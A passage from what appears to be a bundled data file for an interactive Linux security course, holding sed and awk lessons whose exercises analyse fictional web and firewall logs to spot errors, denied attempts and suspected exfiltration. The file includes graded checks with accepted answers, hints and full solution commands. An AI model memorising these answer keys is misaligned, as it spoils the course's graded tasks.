<pre><code>sed &#39;/^\\[database\\]/,/^\\[mail\\]/s/^port = .*/port = 5433/&#39; booking.conf
</code></pre>
<p>This replaces the port, but only between <code>[database]</code> and <code>[mail]</code>. The square brackets need a backslash, because they are special in a pattern.</p>
<h2 id="s-delete-print-add">Delete, print, add</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>/^#/d</code></td>
<td>Delete lines that begin with #</td>
</tr>
<tr>
<td><code>/^$/d</code></td>
<td>Delete empty lines</td>
</tr>
<tr>
<td><code>-n &#39;10,20p&#39;</code></td>
<td>Print only lines 10 to 20</td>
</tr>
<tr>
<td><code>-n &#39;/a/,/b/p&#39;</code></td>
<td>Print only a range</td>
</tr>
<tr>
<td><code>/x/a text</code></td>
<td>Add a line <strong>after</strong> each match (append)</td>
</tr>
<tr>
<td><code>/x/i text</code></td>
<td>Add a line <strong>before</strong> (insert)</td>
</tr>
<tr>
<td><code>/x/c text</code></td>
<td>Replace the whole line (change)</td>
</tr>
<tr>
<td><code>5q</code></td>
<td>Stop after line 5</td>
</tr>
</tbody></table></div>
<p><code>p</code> without <code>-n</code> prints the line twice, because sed prints every line anyway.</p>
<h2 id="s-reuse-what-you-found">Reuse what you found</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>In the new text</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>&amp;</code></td>
<td>Everything that was matched</td>
</tr>
<tr>
<td><code>\\1</code>, <code>\\2</code></td>
<td>The text of group 1, group 2</td>
</tr>
<tr>
<td><code>\\U</code>, <code>\\L</code>, <code>\\E</code></td>
<td>From here on in capital letters, small letters, normal again (GNU sed)</td>
</tr>
</tbody></table></div>
<pre><code>s/^debug/#&amp;/                          debug = on     becomes  #debug = on
s/(.+) (.+)/\\2, \\1/                   Lily Bright    becomes  Bright, Lily
s#^(..)/(..)/(....)#\\3-\\2-\\1#         16/11/2026     becomes  2026-11-16
</code></pre>
<p>With <code>-E</code>, a group is <code>( )</code>. Without it, you have to write <code>\\( \\)</code>. A date such as 2026-11-16 has the biggest part first, so a normal sort brings it into the right order.</p>
<h2 id="s-join-lines">Join lines</h2>
<p>sed works on one line at a time. But some events take several lines, for example a stack trace, and then grep and sort tear them apart. This recipe joins every line that begins with <code>    at</code> to the line before:</p>
<pre><code>sed -e &#39;:a&#39; -e &#39;$!N;s/\\n    at / &lt; at /;ta&#39; -e &#39;P;D&#39; booking.log
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>:a</code></td>
<td>A label, a place to jump to</td>
</tr>
<tr>
<td><code>$!N</code></td>
<td>If this is not the last line, add the next one, with <code>\\n</code> between them</td>
</tr>
<tr>
<td><code>s/\\n    at / &lt; at /</code></td>
<td>If the second one begins with <code>    at</code>, glue them together</td>
</tr>
<tr>
<td><code>ta</code></td>
<td>If that worked, jump to <code>:a</code> and try the next line</td>
</tr>
<tr>
<td><code>P;D</code></td>
<td>Print the first line, keep the second one, and start again</td>
</tr>
</tbody></table></div>
<p>You do not have to invent such things. Know that they exist, understand them, and keep them in your notes. For anything longer, use awk or a small script.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/sed/manual/sed.html" target="_blank" rel="noopener noreferrer">GNU sed manual</a></li>
<li><a href="https://pubs.opengroup.org/onlinepubs/9799919799/utilities/sed.html" target="_blank" rel="noopener noreferrer">POSIX: sed</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"07-awk-fields",title:"awk, columns that can count",summary:"grep finds lines, awk understands them. Take columns, compare numbers, add them up, and find out which machine talks too much.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["linux","awk","logs","firewall"],objectives:["Print and rearrange columns","Choose lines by their numbers","Add up and calculate averages","Read CSV and key=value logs"],standards:{mitre_attack:["T1041","T1048"],nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["awk1"],apps:["terminal","files","editor","guide"],open:["terminal"],banner:!1,notify:{title:"From: Mary",body:"The line to the internet was full last night. The firewall log is ~/fw.log. I also have three small questions about other files.",icon:"report"}},checks:[{id:"cols",title:"Print only the address and the status code of every line in `access.log`",detail:"These are columns 1 and 9.",type:"simulated_state",condition:"said(/^\\s*g?awk .*access\\.log/, /^\\d+(\\.\\d+){3} \\d{3}\\n\\d+(\\.\\d+){3} \\d{3}\\n/)",see:{t:"Lines and fields",id:"s-lines-and-fields"},near:[{k:"cmd",re:'^g?awk "\\{',fl:"",html:"In double quotes, the shell replaces <code>$1</code> with nothing. Use single quotes."},{k:"cmd",re:"^g?awk '\\{ ?print \\$1 \\$9",fl:"",html:"Without the comma, both values stick together."},{k:"cmd",re:"^g?awk '\\{ ?print 1, ?9",fl:"",html:"That prints the numbers 1 and 9. A field needs a dollar sign."}],hints:["The action is <code>print</code>. The fields are called <code>$1</code> and <code>$9</code>.","A comma between them prints a space. Do not forget the braces.","<code>awk &#39;{print $1, $9}&#39; access.log</code>"],learnHtml:"awk splits each line at the spaces and gives every part a number. You say which ones you want. The braces hold the action, and the single quotes keep the shell away from the dollar signs.",answer:{cmds:["awk '{print $1, $9}' access.log"]},titleHtml:"Print only the address and the status code of every line in <code>access.log</code>",detailHtml:"These are columns 1 and 9."},{id:"last",title:"The columns in `connections.txt` are not aligned. Which address, with port, does the process `update-svc` talk to?",type:"answer_submitted",prompt:"Address:port",accept:["198.51.100.77:8443"],see:{t:"Condition and action",id:"s-condition-and-action"},near:[{k:"cmd",re:'\\$6 = "',fl:"",html:"One <code>=</code> changes the field. To compare, write <code>==</code>."},{k:"cmd",re:"== update-svc",fl:"",html:"Without quotes, awk takes this as variables and calculates. Write <code>&quot;update-svc&quot;</code>."},{k:"ans",v:"10.20.4.25:51230",html:"That is our own side. The other side is field 5."}],hints:["The process is field 6. Compare it with a text in double quotes.","<code>$6 == &quot;update-svc&quot;</code> is the condition, and field 5 is the other side.","<code>awk &#39;$6 == &quot;update-svc&quot; {print $5}&#39; connections.txt</code> prints <strong>198.51.100.77:8443</strong>."],learnHtml:"The columns here are filled up with different numbers of spaces. <code>cut</code> would fail, awk does not care. In front of the braces stands the condition: only lines in which field 6 is <code>update-svc</code>.",answer:{v:"198.51.100.77:8443"},titleHtml:"The columns in <code>connections.txt</code> are not aligned. Which address, with port, does the process <code>update-svc</code> talk to?"},{id:"errors",title:"How many requests in `access.log` ended with a status of 500 or higher?",type:"answer_submitted",prompt:"Number",accept:["21"],see:{t:"Condition and action",id:"s-condition-and-action"},near:[{k:"cmd",re:"\\$9 > 500",fl:"",html:"This leaves out 500 itself. Write <code>&gt;=</code>."},{k:"cmd",re:"\\$9 == 500",fl:"",html:"That counts only the code 500, but 502 is an error too."}],hints:["The condition is a comparison of field 9.","Count with a variable: <code>{n++}</code>, and print it at the <code>END</code>.","<code>awk &#39;$9 &gt;= 500 {n++} END {print n}&#39; access.log</code> prints <strong>21</strong>."],learnHtml:"With grep, &quot;500 or higher&quot; is hard to say. awk compares numbers. Codes from 500 on mean that the server itself had a problem, and here they belong to the crash this morning.",answer:{v:"21"},titleHtml:"How many requests in <code>access.log</code> ended with a status of 500 or higher?"},{id:"sum",title:"How many bytes did the web server send in total? Column 10",type:"answer_submitted",prompt:"Bytes",accept:["28982445"],see:{t:"Count and add",id:"s-count-and-add"},near:[{k:"cmd",re:"print s\\}'",fl:"",html:"Is there an <code>END</code> in front of it? Otherwise you see the total after every line."},{k:"cmd",re:"s \\+= 10",fl:"",html:"This adds the number 10 each time. The field is <code>$10</code>."},{k:"cmd",re:"s = \\$10",fl:"",html:"That keeps only the last value. To add, write <code>+=</code>."}],hints:["<code>s += $10</code> adds field 10 to the variable <code>s</code>.","The total can be printed only at the end: <code>END {print s}</code>.","<code>awk &#39;{s += $10} END {print s}&#39; access.log</code> prints <strong>28982445</strong>."],learnHtml:"A variable begins at 0 the first time you use it. For each line, you add the size of the answer. When all lines are done, the block behind <code>END</code> prints the total.",answer:{v:"28982445"},titleHtml:"How many bytes did the web server send in total? Column 10"},{id:"avg",title:"And how many bytes per request, on average? Round to a whole number",type:"answer_submitted",prompt:"Bytes",accept:["12678"],see:{t:"Count and add",id:"s-count-and-add"},near:[{k:"cmd",re:"s ?\\/ ?NF",fl:"",html:"<code>NF</code> is the number of fields in a line. You need <code>NR</code>."}],hints:["The average is the total divided by the number of lines.","<code>END {print s / NR}</code> shows it with decimals.","<code>awk &#39;{s += $10} END {printf &quot;%.0f\\n&quot;, s / NR}&#39; access.log</code> prints <strong>12678</strong>."],learnHtml:"In the <code>END</code> block, <code>NR</code> still holds the number of the last line, so it is the number of all lines. <code>printf &quot;%.0f&quot;</code> rounds. <code>%d</code> would only cut off the decimals.",answer:{v:"12678"},titleHtml:"And how many bytes per request, on average? Round to a whole number"},{id:"huge",title:"One answer was bigger than a million bytes. Who got it?",type:"answer_submitted",prompt:"Address",accept:["198.51.100.201"],see:{t:"Condition and action",id:"s-condition-and-action"},near:[{k:"ans",v:"4811032",html:"That is the size. Who asked for it?"},{k:"ans",v:"/export/customers.csv",html:"That is what was downloaded. The question is who did it."}],hints:["The condition compares field 10 with 1000000.","<code>awk &#39;$10 &gt; 1000000&#39; access.log</code> prints the whole line.","<code>awk &#39;$10 &gt; 1000000 {print $1, $7}&#39; access.log</code> shows <strong>198.51.100.201</strong>, and the path of the export."],learnHtml:"The largest answer stands out, if you ask for it. A customer page has a few thousand bytes. Five million bytes in one answer means that somebody downloaded a lot of data at once.",answer:{v:"198.51.100.201"},titleHtml:"One answer was bigger than a million bytes. Who got it?"},{id:"users",title:"In `/etc/passwd`, normal people have a user id (column 3) from 1000 to 59999. How many are there?",detail:"The columns are separated by colons.",type:"answer_submitted",prompt:"Number",accept:["5","five"],see:{t:"Another separator",id:"s-another-separator"},near:[{k:"cmd",re:"^g?awk '\\$3 ?>",fl:"",html:"Without <code>-F:</code>, awk splits at spaces, and field 3 is empty."},{k:"ans",v:"6",html:"One of them is <code>nobody</code> with 65534. Leave out everything from 60000 on."}],hints:["<code>-F:</code> splits at colons.","Two conditions at once: <code>$3 &gt;= 1000 &amp;&amp; $3 &lt; 60000</code>.","<code>awk -F: &#39;$3 &gt;= 1000 &amp;&amp; $3 &lt; 60000 {print $1}&#39; /etc/passwd</code> shows <strong>5</strong> names."],learnHtml:"<code>/etc/passwd</code> holds one account per line, with colons between the fields. Accounts for programs have small ids. The ids from 1000 on belong to people, and 65534 is <code>nobody</code>, which belongs to no one.",answer:{v:"5"},titleHtml:"In <code>/etc/passwd</code>, normal people have a user id (column 3) from 1000 to 59999. How many are there?",detailHtml:"The columns are separated by colons."},{id:"cold",title:"`crates.csv` lists containers. How many kilograms are in the ones below 0 degrees, together?",detail:"The first line is a header. The temperature is column 3, the weight column 4.",type:"answer_submitted",prompt:"Kilograms",accept:["266149"],see:{t:"Another separator",id:"s-another-separator"},near:[{k:"cmd",re:"^g?awk '.*crates",fl:"",html:"Without <code>-F,</code>, the whole line is one field."},{k:"cmd",re:"\\$4 < 0",fl:"",html:"The temperature is column 3. Column 4 is the weight."}],hints:["The separator is a comma. The conditions are <code>NR &gt; 1</code> and <code>$3 &lt; 0</code>.","The action adds the weight: <code>{w += $4}</code>. Print it at the <code>END</code>.","<code>awk -F, &#39;NR &gt; 1 &amp;&amp; $3 &lt; 0 {w += $4} END {print w}&#39; crates.csv</code> prints <strong>266149</strong>."],learnHtml:"<code>NR &gt; 1</code> skips the header, because it has no numbers. Then you combine two conditions, and add up the fourth column. This kind of question normally needs a spreadsheet and ten minutes.",answer:{v:"266149"},titleHtml:"<code>crates.csv</code> lists containers. How many kilograms are in the ones below 0 degrees, together?",detailHtml:"The first line is a header. The temperature is column 3, the weight column 4."},{id:"warm",title:"Save the containers that are at 20 degrees or more to `~/warm.csv`, as `berth;container`, without a header",type:"simulated_state",condition:"has(/home/learner/warm.csv, /^(\\d;HLXU\\d{7}\\n)+$/) && lines(/home/learner/warm.csv, 6)",see:{t:"Nice output",id:"s-nice-output"},near:[{k:"if",cond:"has(/home/learner/warm.csv, /berth/)",html:"The header is still in it. Add <code>NR &gt; 1</code>."},{k:"if",cond:"has(/home/learner/warm.csv, /^HLXU/)",html:"The order is wrong: first the berth, then the container."},{k:"if",cond:"has(/home/learner/warm.csv, /^\\d HLXU/)",html:"There is a space between them. Set <code>-v OFS=&#39;;&#39;</code>, or print <code>$2 &quot;;&quot; $1</code>."},{k:"if",cond:"exists(/home/learner/warm.csv) && has(/home/learner/warm.csv, /^\\d;HLXU/)",html:"The form is right, but not the number of lines. Is it 20 degrees <strong>or more</strong>?"}],hints:["Print field 2 first, then field 1. Skip the header with <code>NR &gt; 1</code>.","<code>-v OFS=&#39;;&#39;</code> sets the separator for the output.","<code>awk -F, -v OFS=&#39;;&#39; &#39;NR &gt; 1 &amp;&amp; $3 &gt;= 20 {print $2, $1}&#39; crates.csv &gt; ~/warm.csv</code>"],learnHtml:"awk can put columns into a new order and with another separator between them. <code>OFS</code> is what a comma in <code>print</code> turns into. Some programs in Europe expect a semicolon in CSV files.",answer:{cmds:["awk -F, -v OFS=';' 'NR > 1 && $3 >= 20 {print $2, $1}' crates.csv > ~/warm.csv"]},titleHtml:"Save the containers that are at 20 degrees or more to <code>~/warm.csv</code>, as <code>berth;container</code>, without a header"},{id:"deny",title:"Now the firewall. Split its lines at spaces **and** equals signs. How many attempts were denied?",type:"answer_submitted",prompt:"Number",accept:["271"],see:{t:"Another separator",id:"s-another-separator"},near:[{k:"cmd",re:"-F ?'? ='?",fl:"",html:"This looks for a space followed by an equals sign. For &quot;one of them&quot;, use a bracket: <code>-F&#39;[ =]&#39;</code>."},{k:"cmd",re:'\\$3 == "DENY"',fl:"",html:"Field 3 is the word action. The value stands behind it, in field 4."}],hints:["<code>-F&#39;[ =]&#39;</code> splits at either of the two characters.","The value behind <code>action=</code> is field 4.","<code>awk -F&#39;[ =]&#39; &#39;$4 == &quot;DENY&quot; {n++} END {print n}&#39; fw.log</code> prints <strong>271</strong>."],learnHtml:"Many security devices write <code>key=value</code>. If you split at both the space and the equals sign, each value gets its own number. The lesson shows the numbers under a line.",answer:{v:"271"},titleHtml:"Now the firewall. Split its lines at spaces <strong>and</strong> equals signs. How many attempts were denied?"},{id:"rdp",title:"How many of the denied ones went to port 3389, the remote desktop of Windows?",type:"answer_submitted",prompt:"Number",accept:["77"],see:{t:"Another separator",id:"s-another-separator"},near:[{k:"cmd",re:"^grep -c 3389",fl:"",html:"This could also match other numbers. With awk, you look only at the port."},{k:"cmd",re:"\\$11 == 3389",fl:"",html:"Field 11 is the word dport. The number stands in field 12."}],hints:["Two conditions, joined with <code>&amp;&amp;</code>. The port is field 12.","<code>$4 == &quot;DENY&quot; &amp;&amp; $12 == 3389</code>","<code>awk -F&#39;[ =]&#39; &#39;$4 == &quot;DENY&quot; &amp;&amp; $12 == 3389 {n++} END {print n}&#39; fw.log</code> prints <strong>77</strong>."],learnHtml:"Port 3389 opens the desktop of a Windows computer to the network. Programs search the whole internet for it, because a weak password there is an open door. Here the firewall stopped them.",answer:{v:"77"},titleHtml:"How many of the denied ones went to port 3389, the remote desktop of Windows?"},{id:"talker",title:"The address 10.20.4.112 is a kiosk in the lobby. How many bytes did it send to 198.51.100.77?",type:"answer_submitted",prompt:"Bytes",accept:["283281956"],see:{t:"Count and add",id:"s-count-and-add"},near:[{k:"cmd",re:"\\$8 == 10\\.20",fl:"",html:"An address is a text for awk. Put it in double quotes."},{k:"cmd",re:'\\$8 == "10\\.20\\.4\\.112" \\{b',fl:"",html:"This adds up everything that the kiosk sent. Limit it to 198.51.100.77 as well, in field 10."}],hints:["Source is field 8, destination field 10, bytes field 14.","Two conditions with texts in quotes, and then <code>b += $14</code>.","<code>awk -F&#39;[ =]&#39; &#39;$8 == &quot;10.20.4.112&quot; &amp;&amp; $10 == &quot;198.51.100.77&quot; {b += $14} END {print b}&#39; fw.log</code> prints <strong>283281956</strong>."],learnHtml:"A kiosk shows a map to visitors. It has no reason to send hundreds of megabytes to an address outside. In a real case, this could be stolen data on its way out: <strong>exfiltration</strong>. Firewalls see it, if somebody adds it up.",answer:{v:"283281956"},titleHtml:"The address 10.20.4.112 is a kiosk in the lobby. How many bytes did it send to 198.51.100.77?"},{id:"report",title:"Write a small report to `~/kiosk.txt`: a line `KIOSK TRAFFIC`, then the time and bytes of every connection of the kiosk with more than 10 MB, and at the end `total` with their number",detail:"One awk program with `BEGIN` and `END`. 10 MB are 10000000 bytes here.",type:"simulated_state",condition:"has(/home/learner/kiosk.txt, /^KIOSK TRAFFIC\\n(2026-11-18T01:\\d\\d:\\d\\dZ\\s+314\\d{5}\\n){9}total:?\\s+9\\n$/i)",see:{t:"Nice output",id:"s-nice-output"},near:[{k:"if",cond:"exists(/home/learner/kiosk.txt) && !has(/home/learner/kiosk.txt, /^KIOSK TRAFFIC/i)",html:"The first line should be <code>KIOSK TRAFFIC</code>. Print it in a <code>BEGIN</code> block."},{k:"if",cond:"has(/home/learner/kiosk.txt, /^KIOSK TRAFFIC/i) && !has(/home/learner/kiosk.txt, /total/i)",html:"The last line is missing: <code>END {print &quot;total&quot;, n}</code>."},{k:"if",cond:"has(/home/learner/kiosk.txt, /total\\s*$/i)",html:"The number behind total is empty. Count with <code>n++</code> in the action."}],hints:["Three parts: <code>BEGIN {print &quot;KIOSK TRAFFIC&quot;}</code>, then a condition with an action, then <code>END</code>.","The condition is <code>$8 == &quot;10.20.4.112&quot; &amp;&amp; $14 &gt; 10000000</code>. Its action prints <code>$1, $14</code> and counts with <code>n++</code>.","<code>awk -F&#39;[ =]&#39; &#39;BEGIN {print &quot;KIOSK TRAFFIC&quot;} $8 == &quot;10.20.4.112&quot; &amp;&amp; $14 &gt; 10000000 {print $1, $14; n++} END {print &quot;total&quot;, n}&#39; fw.log &gt; ~/kiosk.txt</code>"],learnHtml:"All parts together: <code>BEGIN</code> prints the title, the middle part chooses the lines and counts, <code>END</code> prints the total. The result can go into a ticket as it is. You will see that it all happened in one quarter of an hour, at night.",answer:{cmds:[`awk -F'[ =]' 'BEGIN {print "KIOSK TRAFFIC"} $8 == "10.20.4.112" && $14 > 10000000 {print $1, $14; n++} END {print "total", n}' fw.log > ~/kiosk.txt`]},titleHtml:"Write a small report to <code>~/kiosk.txt</code>: a line <code>KIOSK TRAFFIC</code>, then the time and bytes of every connection of the kiosk with more than 10 MB, and at the end <code>total</code> with their number",detailHtml:"One awk program with <code>BEGIN</code> and <code>END</code>. 10 MB are 10000000 bytes here."}],flags:[],quiz:[{id:"q1",prompt:"What is `$NF`?",options:["The name of the file that awk reads","The last field of the line","The number of fields in the line","The number of the current line"],correct:1,explanation:"`NF` is the number of fields, for example 7. `$NF` is then field 7, the last one.",promptHtml:"What is <code>$NF</code>?",optionsHtml:["The name of the file that awk reads","The last field of the line","The number of fields in the line","The number of the current line"],explHtml:"<code>NF</code> is the number of fields, for example 7. <code>$NF</code> is then field 7, the last one."},{id:"q2",prompt:"Why is awk often better than `cut` for the output of other commands?",options:["It is newer, and Linux will soon remove cut","It takes any number of spaces as one separator","cut can print only one column at a time","It can also read binary files"],correct:1,explanation:"cut sees an empty field between two spaces. awk splits at groups of spaces and tabs, unless you say something else with `-F`.",promptHtml:"Why is awk often better than <code>cut</code> for the output of other commands?",optionsHtml:["It is newer, and Linux will soon remove cut","It takes any number of spaces as one separator","cut can print only one column at a time","It can also read binary files"],explHtml:"cut sees an empty field between two spaces. awk splits at groups of spaces and tabs, unless you say something else with <code>-F</code>."},{id:"q3",prompt:"When does the block behind `END` run?",options:["Once, after the last line","When the program finds an error","After every line","Before the first line"],correct:0,explanation:"So it is the place for totals. `BEGIN` runs once before the first line, good for headers and settings.",promptHtml:"When does the block behind <code>END</code> run?",optionsHtml:["Once, after the last line","When the program finds an error","After every line","Before the first line"],explHtml:"So it is the place for totals. <code>BEGIN</code> runs once before the first line, good for headers and settings."},{id:"q4",prompt:"`awk '$9 == 404'` has no block in braces. What happens with the lines that match?",options:["They are deleted from the file","They are only counted","Nothing","They are printed"],correct:3,explanation:"Printing the whole line is what awk does if you do not say anything else.",promptHtml:"<code>awk &#39;$9 == 404&#39;</code> has no block in braces. What happens with the lines that match?",optionsHtml:["They are deleted from the file","They are only counted","Nothing","They are printed"],explHtml:"Printing the whole line is what awk does if you do not say anything else."},{id:"q5",prompt:'You use `$1` inside of double quotes: `awk "{print $1}" file`. What goes wrong?',options:["Nothing, awk treats both kinds of quotes the same","The shell replaces `$1` first","awk prints a dollar sign","Double quotes are slower with big files"],correct:1,explanation:"In a normal shell, `$1` is empty, so awk gets `{print }` and prints whole lines. Always use single quotes.",promptHtml:"You use <code>$1</code> inside of double quotes: <code>awk &quot;{print $1}&quot; file</code>. What goes wrong?",optionsHtml:["Nothing, awk treats both kinds of quotes the same","The shell replaces <code>$1</code> first","awk prints a dollar sign","Double quotes are slower with big files"],explHtml:"In a normal shell, <code>$1</code> is empty, so awk gets <code>{print }</code> and prints whole lines. Always use single quotes."}],groups:[{title:"Columns",checks:["cols","last","errors"]},{title:"Count and add",checks:["sum","avg","huge"]},{title:"Other separators",checks:["users","cold","warm"]},{title:"The firewall",checks:["deny","rdp","talker","report"]}],walk:`<ol>
<li><code>awk &#39;{print $1, $9}&#39; access.log</code></li>
<li><code>awk &#39;$6 == &quot;update-svc&quot; {print $5}&#39; connections.txt</code></li>
<li><code>awk &#39;$9 &gt;= 500 {n++} END {print n}&#39; access.log</code></li>
<li><code>awk &#39;{s += $10} END {print s}&#39; access.log</code></li>
<li><code>awk &#39;{s += $10} END {printf &quot;%.0f\\n&quot;, s / NR}&#39; access.log</code></li>
<li><code>awk &#39;$10 &gt; 1000000 {print $1, $7}&#39; access.log</code></li>
<li><code>awk -F: &#39;$3 &gt;= 1000 &amp;&amp; $3 &lt; 60000 {print $1}&#39; /etc/passwd</code></li>
<li><code>awk -F, &#39;NR &gt; 1 &amp;&amp; $3 &lt; 0 {w += $4} END {print w}&#39; crates.csv</code></li>
<li><code>awk -F, -v OFS=&#39;;&#39; &#39;NR &gt; 1 &amp;&amp; $3 &gt;= 20 {print $2, $1}&#39; crates.csv &gt; ~/warm.csv</code></li>
<li><code>awk -F&#39;[ =]&#39; &#39;$4 == &quot;DENY&quot; {n++} END {print n}&#39; fw.log</code></li>
<li><code>awk -F&#39;[ =]&#39; &#39;$4 == &quot;DENY&quot; &amp;&amp; $12 == 3389 {n++} END {print n}&#39; fw.log</code></li>
<li><code>awk -F&#39;[ =]&#39; &#39;$8 == &quot;10.20.4.112&quot; &amp;&amp; $10 == &quot;198.51.100.77&quot; {b += $14} END {print b}&#39; fw.log</code></li>
<li>The report, with <code>BEGIN</code> and <code>END</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to print columns in any order</li>
<li>How to choose lines by the value of a column</li>
<li>How to add up, count and calculate an average</li>
<li>How to read CSV files and logs with <code>key=value</code></li>
</ul>
<h2 id="s-lines-and-fields">Lines and fields</h2>
<p>awk reads a file line by line. It splits each line into <strong>fields</strong> and runs your program on it. The program stands in single quotes:</p>
<pre><code>awk &#39;{print $1, $9}&#39; access.log
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Name</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>$1</code>, <code>$2</code></td>
<td>Field 1, field 2</td>
</tr>
<tr>
<td><code>$0</code></td>
<td>The whole line</td>
</tr>
<tr>
<td><code>NF</code></td>
<td>The number of fields in this line</td>
</tr>
<tr>
<td><code>$NF</code></td>
<td>The last field, <code>$(NF-1)</code> the one before</td>
</tr>
<tr>
<td><code>NR</code></td>
<td>The number of the line</td>
</tr>
<tr>
<td><code>FILENAME</code></td>
<td>The name of the file</td>
</tr>
</tbody></table></div>
<p>awk takes any number of spaces and tabs as <strong>one</strong> separator. That is why it is so good for the output of other commands, where the columns are filled up with spaces.</p>
<p>A comma between two things prints a space between them. Without the comma, they stick together. Text goes into double quotes: <code>{print $1 &quot; got &quot; $9}</code>.</p>
<h2 id="s-condition-and-action">Condition and action</h2>
<p>Every part of an awk program has two halves:</p>
<pre><code>condition { action }
</code></pre>
<p>For each line, awk checks the condition. If it is true, it runs the action. You may leave out one of them:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Program</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>{print $1}</code></td>
<td>No condition: for every line</td>
</tr>
<tr>
<td><code>$9 == 404</code></td>
<td>No action: print the whole line</td>
</tr>
<tr>
<td><code>$9 &gt;= 500 {print $7}</code></td>
<td>Both</td>
</tr>
<tr>
<td><code>/admin/ {print $1}</code></td>
<td>Condition is a pattern, like grep</td>
</tr>
<tr>
<td><code>$7 ~ /admin/</code></td>
<td>The pattern must be in field 7</td>
</tr>
<tr>
<td><code>$7 !~ /admin/</code></td>
<td>It must not be in field 7</td>
</tr>
<tr>
<td><code>NR &gt; 1</code></td>
<td>Skip the first line</td>
</tr>
</tbody></table></div>
<p>Compare with <code>==</code>, <code>!=</code>, <code>&lt;</code>, <code>&lt;=</code>, <code>&gt;</code>, <code>&gt;=</code>. Combine with <code>&amp;&amp;</code> (and), <code>||</code> (or) and <code>!</code> (not). One <code>=</code> is not a comparison: it changes the value.</p>
<p>Numbers are compared as numbers, texts as texts. A text needs quotes: <code>$4 == &quot;DENY&quot;</code>.</p>
<h2 id="s-count-and-add">Count and add</h2>
<p>You can invent a variable by using it. It begins as 0, or as an empty text.</p>
<pre><code>awk &#39;$9 &gt;= 500 {n++} END {print n}&#39; access.log
awk &#39;{s += $10} END {print s}&#39; access.log
awk &#39;{s += $10} END {print s / NR}&#39; access.log
</code></pre>
<p><code>n++</code> adds 1. <code>s += $10</code> adds the value of field 10. A <code>-</code> in this field counts as 0.</p>
<p><code>END</code> stands for a condition that is true once, after the last line. There, <code>NR</code> still holds the number of the last line, so <code>s / NR</code> is the average. <code>BEGIN</code> is true once, before the first line.</p>
<p>If nothing matched, <code>print n</code> prints an empty line. <code>print n + 0</code> prints 0.</p>
<h2 id="s-another-separator">Another separator</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Splits at</th>
</tr>
</thead>
<tbody><tr>
<td><code>-F:</code></td>
<td>A colon, as in <code>/etc/passwd</code></td>
</tr>
<tr>
<td><code>-F,</code></td>
<td>A comma</td>
</tr>
<tr>
<td><code>-F&#39;\\t&#39;</code></td>
<td>A tab</td>
</tr>
<tr>
<td><code>-F&#39;[ =]&#39;</code></td>
<td>A space <strong>or</strong> an equals sign</td>
</tr>
</tbody></table></div>
<p>More than one character is a regular expression. A line of the firewall then falls apart like this:</p>
<pre><code>2026-11-17T06:01:52Z fw01 action=DENY proto=TCP src=203.0.113.142 dst=203.0.113.200 dport=23 bytes=0
1                    2    3      4    5     6   7   8             9   10            11    12 13    14
</code></pre>
<p>The names are in the odd fields, the values behind them in the even ones. This works as long as every line has the same order.</p>
<p>A simple <code>-F,</code> is only good for simple CSV files. If a comma can stand inside of quotes, you need the tools of lab 11.</p>
<h2 id="s-nice-output">Nice output</h2>
<p><code>printf</code> prints exactly in the form that you want. It does not add a line end, so you write <code>\\n</code> yourself.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Code</th>
<th>Prints</th>
</tr>
</thead>
<tbody><tr>
<td><code>%s</code></td>
<td>Text</td>
</tr>
<tr>
<td><code>%d</code></td>
<td>A whole number, the rest is cut off</td>
</tr>
<tr>
<td><code>%.0f</code>, <code>%.2f</code></td>
<td>A rounded number, with 0 or 2 decimals</td>
</tr>
<tr>
<td><code>%-20s</code></td>
<td>Text in 20 columns, on the left</td>
</tr>
<tr>
<td><code>%8d</code></td>
<td>A number in 8 columns, on the right</td>
</tr>
</tbody></table></div>
<p><code>-v OFS=&#39;;&#39;</code> changes what a comma in <code>print</code> puts between the fields.</p>
<p>A small report with everything in it:</p>
<pre><code>awk &#39;BEGIN {print &quot;BIG ANSWERS&quot;}
     $10 &gt; 200000 {print $4, $10; n++}
     END {print &quot;total&quot;, n}&#39; access.log
</code></pre>
<h2 id="s-which-awk-is-it">Which awk is it?</h2>
<p>awk is a language with several versions. On Ubuntu, the default is often <strong>mawk</strong>, which is small and fast. This server has <strong>GNU awk</strong>, gawk, which knows more functions. <code>awk --version</code> tells you. Everything in this lab works in both. If a program from the internet does not run, try <code>sudo apt install gawk</code> first.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/gawk/manual/gawk.html" target="_blank" rel="noopener noreferrer">The GNU awk user&#39;s guide</a></li>
<li><a href="https://pubs.opengroup.org/onlinepubs/9799919799/utilities/awk.html" target="_blank" rel="noopener noreferrer">POSIX: awk</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"08-awk-programs",title:"awk, small programs",summary:"With a memory, awk becomes a detective. Group, look up names, catch a guessed password, and find the minutes that are missing in a log.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["linux","awk","detection","logs"],objectives:["Count and add per group with arrays","Combine two files","Follow events that belong together","Find gaps in a log"],standards:{mitre_attack:["T1110.001","T1071.001","T1070","T1041"],nist:["SP 800-92","SP 800-61"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["awk2"],apps:["terminal","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From: Mary",body:"The kiosk is not the only strange thing. I need to know who guessed a password, and whether our firewall log is complete. Please bring evidence.",icon:"report"}},checks:[{id:"group",title:"Count the lines of `access.log` per status code, with one awk program. How many different codes are there?",type:"answer_submitted",prompt:"Number",accept:["7","seven"],see:{t:"Arrays: 